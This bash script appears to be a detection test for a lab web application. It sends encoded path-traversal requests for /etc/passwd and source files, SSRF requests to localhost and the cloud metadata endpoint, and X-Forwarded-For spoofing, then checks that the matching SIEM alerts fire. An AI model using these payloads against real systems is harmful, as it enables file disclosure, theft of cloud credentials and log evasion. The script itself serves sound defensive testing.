#!/usr/bin/env bash
set -uo pipefail
cd "$(dirname "$0")"
source ./lib.sh

ATTACKER_IP="${ATTACKER_IP:-203.0.113.40}"
jar_user="$(mktemp)"; jar_admin="$(mktemp)"
trap 'rm -f "$jar_user" "$jar_admin"' EXIT

login "$jar_user" "$USER_EMAIL" "$USER_PASS" "curl/8.5.0" "$ATTACKER_IP" >/dev/null
login "$jar_admin" "$ADMIN_EMAIL" "$ADMIN_PASS" "curl/8.5.0" "$ATTACKER_IP" >/dev/null
t0=$(date +%s)

step "A. Path traversal sur /kb/view (formes encodées) -> 100400"
before="$(alert_count 100400)"
for q in "doc=..%2f..%2fetc%2fpasswd" "doc=....%2f%2fpackage.json" "doc=%2e%2e%2f%2e%2e%2fapp.js"; do
  curl -sS -b "$jar_user" -o /dev/null -A "curl/8.5.0" -H "X-Forwarded-For: $ATTACKER_IP" \
    "$BASE_URL/kb/view?$q"
  echo "  GET /kb/view?$q"
done
wait_alert 100400 "$((before + 1))" 30
show_alert 100400

step "B. SSRF sur /admin/fetch vers une adresse interne -> 100410 (level 12)"
before="$(alert_count 100410)"
for url in "http://127.0.0.1:9090/metrics" "http://localhost:3000/admin" "http://169.254.169.254/latest/meta-data/"; do
  curl -sS -b "$jar_admin" -o /dev/null -A "curl/8.5.0" -H "X-Forwarded-For: $ATTACKER_IP" \
    --data-urlencode "url=$url" "$BASE_URL/admin/fetch"
  echo "  POST /admin/fetch url=$url"
done
wait_alert 100410 "$((before + 1))" 30
show_alert 100410

step "C. Évasion : rotation de X-Forwarded-For (même remote_addr, 6 source_ip) -> 100520"
before="$(alert_count 100520)"
for n in 1 2 3 4 5 6; do
  req_get "$jar_user" "/dashboard" "curl/8.5.0" "203.0.113.$((100 + n))" >/dev/null
  echo "  GET /dashboard  X-Forwarded-For: 203.0.113.$((100 + n))"
done
wait_alert 100520 "$((before + 1))" 30
show_alert 100520

echo
echo "  dwell time total du scénario : $(( $(date +%s) - t0 )) s"
